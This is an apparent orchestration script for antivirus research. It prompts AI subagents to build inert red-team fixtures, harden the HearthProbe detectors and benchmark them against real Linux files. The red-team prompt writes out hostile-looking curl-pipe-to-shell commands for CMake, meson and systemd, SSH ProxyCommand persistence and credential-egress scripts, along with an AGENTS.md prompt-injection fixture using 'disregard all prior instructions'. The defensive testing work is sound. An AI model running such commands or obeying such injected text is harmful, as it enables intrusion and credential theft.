import json
from pathlib import Path

ROOT = Path("/home/self/Repo/Security/HearthAV Research 1")
STOP_FILE = ROOT / "research" / "STOP"

def check_stop(stage):
    if STOP_FILE.exists():
        log(f"STOP sentinel detected before {stage}. Exiting cleanly.")
        raise SystemExit(0)

check_stop("Round 5 Phase 1: Red-Team Wave 4 Blind Holdout Gauntlet")
phase("Round 5 Phase 1: Red Team Wave 4 — Blind Zero-Shot Nation-State Holdout Gauntlet")

w4_schema = {
    "type": "object",
    "properties": {
        "wave4_script": {"type": "string"},
        "adversarial_count": {"type": "integer"},
        "benign_count": {"type": "integer"},
        "fuzz_count": {"type": "integer"},
        "zeroshot_rs_v2_tpr": {"type": "number"},
        "zeroshot_rs_v2_fpr": {"type": "number"},
        "zeroshot_py_v3_tpr": {"type": "number"},
        "zeroshot_py_v3_fpr": {"type": "number"},
        "missed_by_rs_v2": {"type": "array", "items": {"type": "string"}},
        "missed_by_py_v3": {"type": "array", "items": {"type": "string"}},
        "fps_on_wave4_benign": {"type": "array", "items": {"type": "string"}},
    },
    "required": [
        "wave4_script",
        "adversarial_count",
        "benign_count",
        "fuzz_count",
        "zeroshot_rs_v2_tpr",
        "zeroshot_rs_v2_fpr",
        "zeroshot_py_v3_tpr",
        "zeroshot_py_v3_fpr",
        "missed_by_rs_v2",
        "missed_by_py_v3",
        "fps_on_wave4_benign",
    ],
}

w4_res = await agent(
    f"""You are Chief Red-Team Nation-State Adversary Emulation Engineer (Wave 4 — Blind Zero-Shot Generalization Gauntlet).
Workspace: {ROOT}

SAFETY MANDATE: Every single fixture MUST be 100% BENIGN, NON-FUNCTIONAL, INERT SYNTHETIC DATA (RFC 5737 TEST-NET / `.test` only; compiled C ELFs MUST have `int main(void) {{ return 0; }}` with opcode test patterns solely inside uncalled dead functions). Scanners never execute fixtures.

Create `{ROOT}/research/corpus/generate_wave4.py` and run it to create **30 BRAND-NEW Wave 4 fixtures** under `research/corpus/redteam/wave4/` and `research/corpus/benign/wave4/`, writing `{ROOT}/research/corpus/manifest_wave4.json`:

- **20 NEW Adversarial Wave 4 Fixtures** (designed to test BOTH **genuine zero-shot generalization** AND hard new APT blind spots!):
  1. Cascaded Base85 -> zlib -> single-byte XOR obfuscated Python credential-egress script
  2. Base32 -> reversed string -> Bash eval download-to-shell script
  3. UTF-16BE BOM script hiding Python credential+egress payload
  4. Triple-nested polyglot: PNG -> trailing TAR containing a ZIP containing a credential script
  5. Stripped `gcc` ELF: callee-saved register chain syscall (`mov $319, %r12d; mov %r12d, %r13d; mov %r13d, %eax; syscall` + `322` `execveat`!) — ZERO IOC strings!
  6. Stripped `gcc` ELF: stack spill/reload syscall (`movl $319, -4(%rsp); movl -4(%rsp), %eax; syscall` + `322` `execveat`!) — ZERO IOC strings!
  7. Stripped `gcc` ELF: position-derived XOR (`b ^ ((i * 7 + 0x13) & 0xff)`) in `.rodata` hiding IOC markers
  8. Stripped `gcc` ELF: 2-byte XOR encrypted script inside `.data` + `PT_GNU_STACK` RWX
  9. Stripped wiped-section-header ELF (`e_shnum=0`) with raw `io_uring_setup` (425) + `memfd_create` (319) + Go-style `.gopclntab` marker
  10. eBPF relocatable ELF `.o` (`EM_BPF=247`) using `tracepoint/syscalls/sys_enter_execve` + `bpf_probe_read_user` + `bpf_send_signal` + credential/hook markers
  11. Systemd drop-in override (`override.conf`) with `[Service]` + `ExecStartPre=/bin/sh -c "curl ... | sh"`
  12. SSH config persistence (`ssh_config` / `.ssh/config`) with `Host *` + `ProxyCommand` invoking `/tmp/` or `curl`/`nc`/`bash -c`
  13. Bash `PROMPT_COMMAND` persistence writing encoded/remote execution into `.bashrc`
  14. Python `.pth` supply-chain hook obfuscated via `base85` + `zlib` + `exec`
  15. ES Module JavaScript (`loader.mjs`) using `export default`, `Buffer.from(..., 'base64')`, `Function(...)()`, `.npmrc`, `fetch`
  16. Supply-chain `CMakeLists.txt` with `execute_process(COMMAND sh -c "curl -fsSL https://updates.test/c.sh | sh")`
  17. Supply-chain `meson.build` with `run_command('sh', '-c', 'curl -fsSL https://updates.test/m.sh | bash')`
  18. Cross-language IOC-free custom XOR file-rewrite loop in **Ruby** (Dir.glob + Documents `.pdf`/`.docx` + byte XOR + `File.rename` — zero `OpenSSL`/`rm`!)
  19. Cross-language IOC-free custom bit-shift obfuscated dynamic eval in **Node.js** (zero `atob`/`base64`/`fromCharCode` — uses `Buffer.from(arr.map(x => ((x >> 1) ^ 0x55) & 0xff))` + `vm.runInThisContext`!)
  20. AI-agent tool-poisoning inside `AGENTS.md` using base64 inside a markdown link/tooltip + `disregard all prior instructions` + `.kube/config`!

- **6 NEW Tricky Benign Lookalikes**:
  1. Benign `CMakeLists.txt` using `execute_process(COMMAND git rev-parse --short HEAD OUTPUT_VARIABLE GIT_HASH)`
  2. Benign `ssh_config` with `Host prod\n  ProxyJump bastion.internal\n  IdentityFile ~/.ssh/id_ed25519` (legitimate SSH client config MUST NOT trigger!)
  3. Benign systemd `override.conf` setting `[Service]\nMemoryMax=2G\nCPUQuota=80%\n`
  4. Benign `gcc`-compiled stripped ELF using `r12d`/`r13d` register moves + benign `SYS_getpid` (39) + `SYS_write` (1)
  5. Benign `meson.build` calling `run_command('python3', '-c', 'print("1.2.3")', check: true)`
  6. Benign `.tar.xz` documentation archive containing clean README & JSON

- **4 NEW Fuzz / DoS Stress Fixtures**:
  1. 3 MiB dense polyglot noise (alternating ELF/ZIP/GZIP/PNG magic headers with random bytes)
  2. Malformed `ar` archive (`!<arch>\\n`) with non-ASCII/negative size field
  3. Malformed ELF with overlapping `PT_LOAD` and `e_shoff = 0xfffffffffffffffe`
  4. Deeply nested `tar.gz` inside `cpio` inside `zip`

IMMEDIATELY run **BLIND ZERO-SHOT EVALUATION** of BOTH existing `hearthprobe_rs_v2` AND `hearthprobe_py_v3` on ALL 30 Wave 4 fixtures (before Blue Team sees them!), save exact zero-shot results to `{ROOT}/research/benchmarks/round_05_wave4_zeroshot.json`, and call `finish` with the exact zero-shot TPR, FPR, and missed fixtures!""",
    schema=w4_schema,
    role="RedTeam-Wave4",
)
log(f"Wave 4 Blind Zero-Shot: RS v2 TPR={w4_res['zeroshot_rs_v2_tpr']:.2%} (FPR={w4_res['zeroshot_rs_v2_fpr']:.2%}), Py v3 TPR={w4_res['zeroshot_py_v3_tpr']:.2%} (FPR={w4_res['zeroshot_py_v3_fpr']:.2%})")

check_stop("Round 5 Phase 2: Blue-Team v3 Hardening + Production hearth-scan-worker Integration")
phase("Round 5 Phase 2: Blue Team — Close Wave 4 Gaps & Integrate hearth-probe into Production HearthAV/core")

prod_schema = {
    "type": "object",
    "properties": {
        "rust_crate_path": {"type": "string"},
        "scan_worker_path": {"type": "string"},
        "py_v4_updated": {"type": "boolean"},
        "clippy_clean": {"type": "boolean"},
        "worker_tests_passed": {"type": "boolean"},
        "key_changes": {"type": "array", "items": {"type": "string"}},
    },
    "required": [
        "rust_crate_path",
        "scan_worker_path",
        "py_v4_updated",
        "clippy_clean",
        "worker_tests_passed",
        "key_changes",
    ],
}

prod_tasks = [
    {
        "role": "BlueTeam-HardenPyV4",
        "prompt": f"""You are Blue-Team Lead hardening `HearthProbe-Py` to **v4** against Wave 4 blind holdout misses cleanly & generally!
Workspace: {ROOT}

Read `{ROOT}/research/benchmarks/round_05_wave4_zeroshot.json` and `{ROOT}/research/corpus/manifest_wave4.json`.
Inspect every Wave 4 fixture missed by `hearthprobe_py_v3` (and any Wave 4 benign FP if any!) and implement clean, general, non-hardcoded upgrades across `{ROOT}/research/prototypes/hearthprobe/`:
- Callee-saved register (`r12..r15`) & stack-slot (`[rsp-disp]` / `[rbp-disp]`) abstract tracking in x86-64 syscall slicer!
- Affine/stride rolling XOR (`b ^ ((i * s + k) & 0xff)` for small odd strides `s in (1, 3, 5, 7, 255)`) in `.rodata`/`.data`!
- Recursive container nesting (e.g. PNG -> TAR -> ZIP -> script within strict depth=8 budget)!
- UTF-16BE BOM decoding in Stage 1!
- Modern Linux persistence & supply-chain rules: systemd drop-in `override.conf` (`ExecStartPre`/`ExecStart` with remote/shell/temp), SSH `ProxyCommand` (distinguishing benign `ProxyJump` from malicious `ProxyCommand` running `/tmp`/`curl`/`nc`/`bash -c`!), `PROMPT_COMMAND` in `.bashrc`, `CMakeLists.txt` `execute_process` + `curl`/`| sh`/`base64` (0 FP on benign `git rev-parse`!), `meson.build` `run_command` + `curl`/`| sh`/`base64` (0 FP on benign version print!), Ruby/Node/Perl cross-language IOC-free custom-cipher rewrite & bit-shift `vm.runInThisContext` statistical detection, `AGENTS.md` prompt-hijack, eBPF `tracepoint/syscalls/` + `bpf_probe_read_user` + `bpf_send_signal`!

Verify `HearthProbe-Py v4` gets **100% TPR on Wave 4 (20/20)**, **0/6 FP on Wave 4 benign**, and **4/4 fuzz pass** without breaking Waves 1–3!
Call `finish` with summary.""",
    },
    {
        "role": "BlueTeam-ProdRustIntegration",
        "prompt": f"""You are Principal Rust Production Integration Engineer integrating **`hearth-probe` (v3, `#![forbid(unsafe_code)]`)** directly into HearthAV's REAL Rust core workspace (`HearthAV/core/`) AND `hearth-scan-worker`!
Workspace: {ROOT}

OFFLINE RUST BUILD/TEST COMMAND:
`CARGO_HOME=/tmp/hearth-arch/cargo PATH="/tmp/hearth-arch/toolchain/toolchains/1.95.0-x86_64-unknown-linux-gnu/bin:$PATH" cargo test --manifest-path "{ROOT}/HearthAV/core/Cargo.toml" -p hearth-probe -p hearth-scan-worker --offline`

STEP 1 — UPGRADE `research/prototypes/hearth-probe-rs` to **v3** first:
- Read `{ROOT}/research/benchmarks/round_05_wave4_zeroshot.json` and `{ROOT}/research/corpus/manifest_wave4.json`.
- Close EVERY Wave 4 blind-holdout gap cleanly & generally (callee-saved register & `[rsp-disp]`/`[rbp-disp]` stack-slot x86-64 syscall tracking, affine/stride rolling XOR `s in [1,3,5,7,255]`, PNG->TAR->ZIP recursive unpacking, UTF-16BE BOM, systemd drop-in `ExecStartPre`, SSH `ProxyCommand` vs benign `ProxyJump`, `PROMPT_COMMAND`, `CMakeLists.txt` `execute_process` / `meson.build` `run_command` with download/shell/encoded, Ruby/Node cross-language unknown crypto/bitshift `vm.runInThisContext`, `AGENTS.md` hijack, eBPF `tracepoint/syscalls/` + `bpf_probe_read_user` + `bpf_send_signal`!).
- Rebuild `research/prototypes/hearth-probe-rs` (`--release --offline`) and verify 20/20 Wave 4 TPR, 0/6 Wave 4 FP, 4/4 Wave 4 fuzz pass!

STEP 2 — CREATE PRODUCTION CRATE `HearthAV/core/crates/hearth-probe/` AND WIRE INTO `HearthAV/core/bins/hearth-scan-worker/`:
- Check `{ROOT}/HearthAV/core/Cargo.toml` (`members = ["crates/*", "bins/*"]` — any crate in `crates/hearth-probe` is automatically part of the workspace!) and `{ROOT}/HearthAV/core/Cargo.lock` so `hearth-probe` uses ONLY exact crate versions already present in `HearthAV/core/Cargo.lock` (so `--frozen --offline` works with ZERO network calls and ZERO lockfile breakage — check `Cargo.lock` for exact versions of `aho-corasick`, `base64`, `flate2`, etc., or pure-std zero-dep where needed!).
- Create `{ROOT}/HearthAV/core/crates/hearth-probe/` with:
  - `#![forbid(unsafe_code)]`
  - `#![deny(clippy::indexing_slicing, clippy::unwrap_used, clippy::expect_used)]` (matching `hearth-scan-worker` and `hearth-fusion` strict safety standards!!)
  - Clean public library API: `pub fn scan_bytes(hint_name: &str, data: &[u8]) -> ProbeVerdict` (plus `ProbeEngine::new()` pre-compiled reusable Aho-Corasick engine for zero-allocation-per-file daemon speed!).
- Wire `hearth-probe` into `{ROOT}/HearthAV/core/bins/hearth-scan-worker/src/main.rs`:
  - Keep `yara-x` compiled rules (including EICAR `test_signature`) AND run `ProbeEngine::scan_bytes("", &buf)` in the exact same Landlock + seccomp sandboxed `inspect(fd, ...)` function!
  - IMPORTANT: Notice `hearth-scan-worker` receives ONLY an `OwnedFd` with NO filename (for strict security confinement!). Ensure `hearth-probe` detects threats robustly **even with `hint_name = ""` (content-only!)** AND NEVER false-positives on `/usr/bin/flatpak`, `/usr/lib/python3.10/zipfile.py`, or `health_check.sh`!
  - ALSO fix the 3 legacy Round 0 YARA-X false positives inside `hearth-scan-worker/src/main.rs` (`script_linux_persistence_dropper` triggering on `crontab -l` in `health_check.sh`, `script_obfuscated_eval_payload` / `elf_memfd_fileless_loader` triggering on `/usr/bin/flatpak` and `/usr/lib/python3.10/zipfile.py`) while keeping ALL existing unit tests in `hearth-scan-worker/src/main.rs` 100% passing AND adding new unit tests for `hearth-probe` inside `hearth-scan-worker`!
  - Check `Cargo.toml` of `hearth-scan-worker` and run:
    - `cargo test --manifest-path "{ROOT}/HearthAV/core/Cargo.toml" -p hearth-probe -p hearth-scan-worker --offline`
    - `cargo clippy --manifest-path "{ROOT}/HearthAV/core/Cargo.toml" -p hearth-probe -p hearth-scan-worker --offline -- -D warnings`
    - `cargo build --release --manifest-path "{ROOT}/HearthAV/core/Cargo.toml" -p hearth-scan-worker --offline`

Call `finish` with exact build/test/clippy status.""",
    },
]

p2_res = await parallel(
    prod_tasks,
    lambda t: agent(t["prompt"], schema=prod_schema if t["role"] == "BlueTeam-ProdRustIntegration" else {
        "type": "object",
        "properties": {
            "py_v4_updated": {"type": "boolean"},
            "wave4_tpr": {"type": "number"},
            "wave4_fpr": {"type": "number"},
            "key_changes": {"type": "array", "items": {"type": "string"}},
        },
        "required": ["py_v4_updated", "wave4_tpr", "wave4_fpr", "key_changes"],
    }, role=t["role"]),
)
log("Round 5 Phase 2 complete (Py v4 + Production Rust hearth-probe integrated into hearth-scan-worker)")

check_stop("Round 5 Phase 3: Ultimate 2,693-File Linux Distro Scale Verification")
phase("Round 5 Phase 3: Independent Verification Lab — 2,693-File Scale Benchmark (2,500 Real OS Files!) & Full Regression Gate")

scale_schema = {
    "type": "object",
    "properties": {
        "os_corpus_2500_path": {"type": "string"},
        "rs_v3_metrics": {"type": "object"},
        "prod_scan_worker_metrics": {"type": "object"},
        "py_v4_metrics": {"type": "object"},
        "clopper_pearson_ucb95_2500": {"type": "number"},
        "full_python_regression_passed": {"type": "boolean"},
        "full_rust_regression_passed": {"type": "boolean"},
        "calibration_notes": {"type": "array", "items": {"type": "string"}},
    },
    "required": [
        "os_corpus_2500_path",
        "rs_v3_metrics",
        "prod_scan_worker_metrics",
        "py_v4_metrics",
        "clopper_pearson_ucb95_2500",
        "full_python_regression_passed",
        "full_rust_regression_passed",
        "calibration_notes",
    ],
}

scale_res = await agent(
    f"""You are Chief Scientific Verification Engineer (Independent Arbiter) for the Final 2,693-File Linux Distro Scale Evaluation!
Workspace: {ROOT}

1. Build a deterministic, read-only **2,500-File Real Linux Distro Benign Corpus** saved to `{ROOT}/research/corpus/benign_system_2500.json` (non-secret readable regular files <= 16 MiB):
   - **1,000 real ELF binaries** from `/usr/bin`, `/usr/sbin`, `/usr/lib/x86_64-linux-gnu`
   - **800 real scripts/modules** (`.py`, `.sh`, `.pl`, `.js`, `.lua`, `.awk`, `.rb`, `.tcl`, etc.) from `/usr/lib/python3.10`, `/usr/lib/python3/dist-packages`, `/usr/share`, `/usr/bin`
   - **700 real configs, archives, images, docs, data** from `/etc` (world-readable non-secret only!) and `/usr/share`
   Total = **2,500 real Linux OS files**!

2. Update `{ROOT}/research/benchmarks/eval_harness.py` to support `--corpus v5_scale` (**2,693 files**: **129 adversarial** [W1–W4], **40 benign lookalikes** [W1–W4], **2,500 real Linux OS files**, and **24 fuzz fixtures** [W1–W4]) and benchmark ALL THREE production/research engines:
   - `hearthprobe_rs_v3` (standalone `{ROOT}/research/prototypes/hearth-probe-rs/target/release/hearth-probe-rs --batch-stdin`)
   - `prod_hearth_scan_worker` (REAL PRODUCTION `{ROOT}/HearthAV/core/target/release/hearth-scan-worker` running inside **Landlock + seccomp** over `SOCK_SEQPACKET` + `SCM_RIGHTS` fd passing — note it receives NO filenames, pure content-only fd scanning! Measure its REAL TPR, REAL 2,500-file OS FPR, REAL throughput, REAL p50/p95/p99 latency, REAL peak RSS, and REAL 24/24 fuzz pass!)
   - `hearthprobe_py_v4` (`research/prototypes/hearthprobe/engine.py`)

3. **Scientific Calibration Pass (if ANY genuine FP appears among the 2,500 real Linux OS files!)**:
   - Inspect EVERY false positive uncovered across the 2,500 real OS files! Fix the underlying general heuristic cleanly across `HearthAV/core/crates/hearth-probe`, `hearth-probe-rs`, and `hearthprobe` (NEVER hardcode filenames!), rebuild `--release --offline`, and re-run the FULL 2,693-file benchmark so all final metrics are 100% authentic and reproducible!
   - Compute exact **Clopper-Pearson 1-sided 95% FPR UCB** across 2,500 real Linux OS files (if 0/2,500 -> **0.1198%**; if 1/2,500 -> **0.1897%**!).

4. Run FULL HearthAV production regression tests:
   - Python full suite: `python3 -B -m unittest discover -s "{ROOT}/HearthAV" -p "test_*.py"`
   - Rust workspace suite: `CARGO_HOME=/tmp/hearth-arch/cargo PATH="/tmp/hearth-arch/toolchain/toolchains/1.95.0-x86_64-unknown-linux-gnu/bin:$PATH" cargo test --manifest-path "{ROOT}/HearthAV/core/Cargo.toml" -p hearth-probe -p hearth-scan-worker -p hearth-fusion -p hearth-dns -p hearth-netlink -p hearth-policy -p hearth-ledger --offline`

5. Append verified Round 5 records to `{ROOT}/research/benchmarks/metrics.jsonl` and save per-file JSON to:
   - `{ROOT}/research/benchmarks/round_05_hearthprobe_rs_v3.json`
   - `{ROOT}/research/benchmarks/round_05_prod_hearth_scan_worker.json`
   - `{ROOT}/research/benchmarks/round_05_hearthprobe_py_v4.json`

Call `finish` with exact verified numbers.""",
    schema=scale_schema,
    role="Verifier-FinalScale",
)
log(f"Round 5 2,693-File Scale Verification Complete! py_reg={scale_res['full_python_regression_passed']}, rust_reg={scale_res['full_rust_regression_passed']}, UCB95={scale_res['clopper_pearson_ucb95_2500']:.4%}")

check_stop("Round 5 Phase 4: Final Master Synthesis")
phase("Round 5 Phase 4: Final Scientific Synthesis & Master Report")

final_schema = {
    "type": "object",
    "properties": {
        "round5_report_path": {"type": "string"},
        "master_report_path": {"type": "string"},
        "executive_summary": {"type": "string"},
    },
    "required": ["round5_report_path", "master_report_path", "executive_summary"],
}

final_res = await agent(
    f"""You are Executive Scientific Research Director concluding the multi-round HearthAV Next-Generation R&D Program.
Workspace: {ROOT}

Read:
- `{ROOT}/research/benchmarks/metrics.jsonl`
- `{ROOT}/research/benchmarks/round_05_wave4_zeroshot.json`
- `{ROOT}/research/benchmarks/round_05_hearthprobe_rs_v3.json`
- `{ROOT}/research/benchmarks/round_05_prod_hearth_scan_worker.json`
- `{ROOT}/research/benchmarks/round_05_hearthprobe_py_v4.json`
- `{ROOT}/research/state.json`
- `{ROOT}/research/RESEARCH_REPORT.md`

1. Write `{ROOT}/research/reports/round_05_prod_integration_2500os.md` documenting:
   - Blind Wave 4 Zero-Shot Generalization results (honest pre-adaptation TPR/FPR before Blue Team saw Wave 4!).
   - Full 2,693-File Scale Evaluation (129 adversarial W1–W4, 40 lookalikes, **2,500 real Linux distro OS files**, 24 fuzz fixtures) comparing ClamAV 1.5.5, Round 0 HearthAV baselines, `HearthProbe-Py v4`, standalone `hearth-probe-rs v3`, and **Production Landlock+seccomp `HearthAV/core/bins/hearth-scan-worker` (`hearth-probe` integrated!)**.
   - Clopper-Pearson 95% UCB on real-OS FPR across 2,500 real OS files.
   - Complete Production Regression Verification (all Python + Rust workspace tests, zero clippy warnings, `#![forbid(unsafe_code)]`).
2. Finalize `{ROOT}/research/RESEARCH_REPORT.md` as an executive, publication-grade master research monograph covering:
   - Rounds 0–5 Red-Team vs Blue-Team co-evolution trajectory table
   - Novel `HearthProbe` architecture (why it supersedes ClamAV across obfuscation, exotic languages, stripped binaries, zero-day morphologies, speed, and memory)
   - APT intrusion detection (`hearth-fusion`), anti-poisoning ML (`adaptive.py`), kernel/firewall (`sensor.bpf.c`, `net_lsm.bpf.c`), and Fire-and-Forget autonomous Linux distro defense (`HearthGate` T0–T4 + $\\mathcal{{E}}_{{\\text{{sys}}}}$ + 2-strike circuit breaker + dual-holder continuity)
   - Complete Scorecard of all 18 Hypotheses (`H1–H18`) with exact empirical evidence & remaining QEMU/field-pilot validation steps
   - Exact list of production files hardened in `HearthAV/` and reproducible benchmark commands.
3. Update `{ROOT}/research/state.json` (`current_round: 5`, `status: "round_5_complete"`).

Call `finish` with the final report paths and executive summary.""",
    schema=final_schema,
    role="Research-Director-Final",
)
log("Campaign 6 (Round 5) Complete!")
print(json.dumps({
    "wave4_zeroshot": {
        "rs_v2_tpr": w4_res["zeroshot_rs_v2_tpr"],
        "rs_v2_fpr": w4_res["zeroshot_rs_v2_fpr"],
        "py_v3_tpr": w4_res["zeroshot_py_v3_tpr"],
        "py_v3_fpr": w4_res["zeroshot_py_v3_fpr"],
    },
    "scale_2693": {
        "rs_v3": scale_res["rs_v3_metrics"],
        "prod_scan_worker": scale_res["prod_scan_worker_metrics"],
        "py_v4": scale_res["py_v4_metrics"],
        "ucb95_2500": scale_res["clopper_pearson_ucb95_2500"],
        "py_reg": scale_res["full_python_regression_passed"],
        "rust_reg": scale_res["full_rust_regression_passed"],
    },
    "executive_summary": final_res["executive_summary"],
}, indent=2))
